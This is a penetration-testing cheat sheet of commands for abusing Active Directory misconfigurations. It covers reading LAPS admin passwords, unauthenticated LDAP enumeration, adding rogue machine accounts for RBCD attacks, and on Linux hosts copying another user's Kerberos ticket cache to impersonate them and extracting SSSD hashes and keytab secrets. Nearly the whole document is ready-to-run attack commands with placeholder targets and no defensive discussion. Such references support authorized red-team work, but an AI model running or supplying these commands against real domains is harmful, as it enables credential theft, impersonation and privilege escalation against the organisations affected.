# AD Account & Configuration Misconfigurations

## Password Misconfigurations

```bash
# Password Not Required (PASSWD_NOTREQD)
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --password-not-required
```

```powershell
# Password Never Expires
Get-DomainUser -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=65536)" | select SamAccountName

# Reversible Encryption Enabled
Get-DomainUser -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=128)" | select SamAccountName

# Fine-Grained Password Policy
Get-ADFineGrainedPasswordPolicy -Filter * | Select Name, MinPasswordLength, LockoutThreshold
Get-ADFineGrainedPasswordPolicySubject -Identity "WeakPolicy"
```

## LAPS Abuse

```bash
# Read LAPS password
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M laps
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M laps
python3 laps.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -l <DC_IP>
bloodyAD -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' --host <DC_IP> get object "CN=<TARGET_COMPUTER>,OU=Workstations,DC=<DOMAIN>,DC=<TLD>" --attr ms-mcs-admpwd
```

```powershell
Get-DomainComputer | Where-Object {$_."ms-mcs-admpwd" -ne $null} | Select-Object Name,"ms-mcs-admpwd"
Find-AdmPwdExtendedRights -Identity "OU=Workstations,DC=<DOMAIN>,DC=<TLD>"
```

## Pre-Windows 2000 Compatible Access

If `Everyone` or `ANONYMOUS LOGON` is a member, unauthenticated LDAP enumeration is possible:

```bash
ldapsearch -x -H ldap://<DC_IP> -b "DC=<DOMAIN>,DC=<TLD>" "(objectClass=user)"
```

```cmd
net group "Pre-Windows 2000 Compatible Access" /domain
```

## Machine Account Quota (`ms-DS-MachineAccountQuota`)

By default, any domain user can add up to 10 machine accounts (used in RBCD attacks):

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M MAQ
impacket-addcomputer '<DOMAIN>/<USERNAME>:<PASSWORD>' -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' -dc-ip <DC_IP>
nxc smb <DC_IP> -u '<FAKE_COMPUTER>$' -p '<PASSWORD>'
```

## Linux/Unix in AD (SSSD, Winbind, Keytabs)

```powershell
Get-DomainComputer -LDAPFilter "(operatingSystem=*Linux*)" | select Name, OperatingSystem
```

```bash
# Kerberos ticket cache
ls /tmp/krb5cc_*
klist -c /tmp/krb5cc_1000
cp /tmp/krb5cc_1000 /tmp/stolen.ccache
export KRB5CCNAME=/tmp/stolen.ccache
impacket-smbclient -k -no-pass '<DOMAIN>/<USERNAME>@<TARGET_FQDN>'

# SSSD cached credentials
ls /var/lib/sss/db/
python3 sssd2hashcat.py /var/lib/sss/db/cache_<DOMAIN>.ldb

# Keytab files
find / -name "*.keytab" 2>/dev/null
klist -kt /etc/krb5.keytab
python3 keytabextract.py /etc/krb5.keytab
```
